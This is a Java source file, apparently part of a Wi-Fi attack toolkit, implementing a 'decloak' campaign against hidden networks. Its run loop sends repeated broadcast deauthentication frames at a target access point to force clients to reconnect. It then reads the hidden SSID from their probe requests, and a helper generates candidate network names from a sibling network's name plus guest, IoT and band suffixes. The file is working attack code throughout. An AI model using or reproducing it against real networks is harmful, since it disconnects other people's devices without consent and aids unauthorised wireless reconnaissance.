package com.opx.oss.engine.attacks;

import com.opx.oss.engine.AccessPoint;
import com.opx.oss.engine.ProbeBook;
import com.opx.oss.engine.ScanBook;
import com.opx.oss.engine.chips.WifiChip;
import com.opx.oss.engine.dot11.Frame;
import com.opx.oss.engine.dot11.Mac;

import org.json.JSONObject;

import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;
import java.util.regex.Pattern;

/**
 * Hidden SSIDs: push the AP's stations off with deauths and read the name they ask for when
 * they come back. The name arrives in a client's probe request, so the campaign waits for the
 * probe book to learn it rather than guessing.
 */
public final class DecloakCampaign extends Campaign {

    private static final int REASON = 7;

    private final ProbeBook probes;
    private final ScanBook book;
    private final int rounds;
    private final long listenMillis;

    public DecloakCampaign(WifiChip chip, String bssid, JSONObject options,
                           ProbeBook probes, ScanBook book) {
        super(chip, bssid, options);
        this.probes = probes;
        this.book = book;
        this.rounds = Math.max(1, options.optInt("rounds", 6));
        this.listenMillis = Math.max(500, options.optLong("listen", 3000));
    }

    @Override
    public String kind() {
        return "decloak";
    }

    // ------------------------------------------------- sibling-name candidates

    /** Band/type suffixes a sibling network of the same router commonly carries. */
    private static final String[] SIBLING_SUFFIXES = {
            "",
            "-Guest", "_Guest", " Guest",
            "-guest", "_guest", " guest",
            "-GUEST", "_GUEST", " GUEST",
            "-Visitor", "_Visitor", " Visitor",
            "-IoT", "_IoT", " IoT",
            "-iot", "_iot", " iot",
            "-IOT", "_IOT", " IOT",
            "-Smart", "_Smart", " Smart",
            "-2.4G", "_2.4G", " 2.4G",
            "-2.4GHz", "_2.4GHz", " 2.4GHz",
            "-2G", "_2G", " 2G",
            "-2", "_2", " 2", "2",
            "-5G", "_5G", " 5G",
            "-5GHz", "_5GHz", " 5GHz",
            "-5", "_5",
            "-Guest-2.4G", "_Guest_2G", "-Guest 2G", "-Guest-2.4G",
            "-Guest-5G", "_Guest_5G", "-Guest 5G", "-Guest-5G",
            "-5G-GUEST", "_5G-GUEST", "-2.4G-GUEST", "_2.4G-GUEST",
            "-5G_Guest", "_5G_Guest", "-2.4G_Guest", "_2.4G_Guest",
            "-EXT", "_EXT", " EXT",
            "-Ext", "_Ext", " Ext",
            "-ext", "_ext", " ext",
            "-EXT2G", "_EXT2G", "-EXT5G", "_EXT5G",
            "-RE", "_RE",
    };

    private static final Pattern SUFFIX_RE = Pattern.compile(
            "[\\s_-]+(?:(?:2[._]?4|5|6)(?:g(?:hz)?)?|guest|visitor|iot|smart)$",
            Pattern.CASE_INSENSITIVE);

    /** SSID without its trailing band and network-type tags: "MyRouter-Guest 5G" -> "MyRouter". */
    public static String stripSuffix(String ssid) {
        if (ssid == null) return "";
        String stripped = SUFFIX_RE.matcher(ssid).replaceAll("");
        while (!stripped.equals(ssid)) {
            ssid = stripped;
            stripped = SUFFIX_RE.matcher(ssid).replaceAll("");
        }
        return ssid;
    }

    /**
     * The sibling SSID itself, then every suffix appended to its stripped base, deduplicated
     * and capped at 32 octets. Empty when the sibling is empty.
     */
    public static List<String> candidatesFromSibling(String siblingSsid) {
        List<String> candidates = new ArrayList<>();
        if (siblingSsid == null || siblingSsid.isEmpty()) return candidates;
        String base = stripSuffix(siblingSsid);
        candidates.add(siblingSsid);
        for (String suffix : SIBLING_SUFFIXES) {
            String candidate = (base + suffix).replaceAll("\\s+$", "");
            if (!candidate.isEmpty() && !candidates.contains(candidate)
                    && candidate.getBytes(StandardCharsets.UTF_8).length <= 32) {
                candidates.add(candidate);
            }
        }
        return candidates;
    }

    @Override
    protected void run(Events events) throws Exception {
        byte[] target = Mac.of(bssid);
        for (int round = 1; round <= rounds && !shouldStop(); round++) {
            for (int burst = 0; burst < 6 && !shouldStop(); burst++) {
                chip.transmit(Frame.deauthAll(target, REASON));
            }
            log(events, "round " + round + ": asked the stations of " + bssid + " to rejoin");
            long deadline = System.currentTimeMillis() + listenMillis;
            while (System.currentTimeMillis() < deadline && !shouldStop()) {
                String ssid = probes.decloakFor(bssid);
                if (ssid != null) {
                    AccessPoint ap = book.get(bssid);
                    if (ap != null && ap.hidden) {
                        ap.ssid = ssid;
                        ap.hidden = false;
                    }
                    log(events, "decloaked: " + ssid);
                    progress(events, 100, "hidden SSID recovered");
                    events.emit(event("targets_updated"));
                    return;
                }
                sleep(200);
            }
            progress(events, (round * 100) / (rounds + 1), "round " + round + " of " + rounds);
        }
        log(events, "no client named this hidden network yet");
    }
}
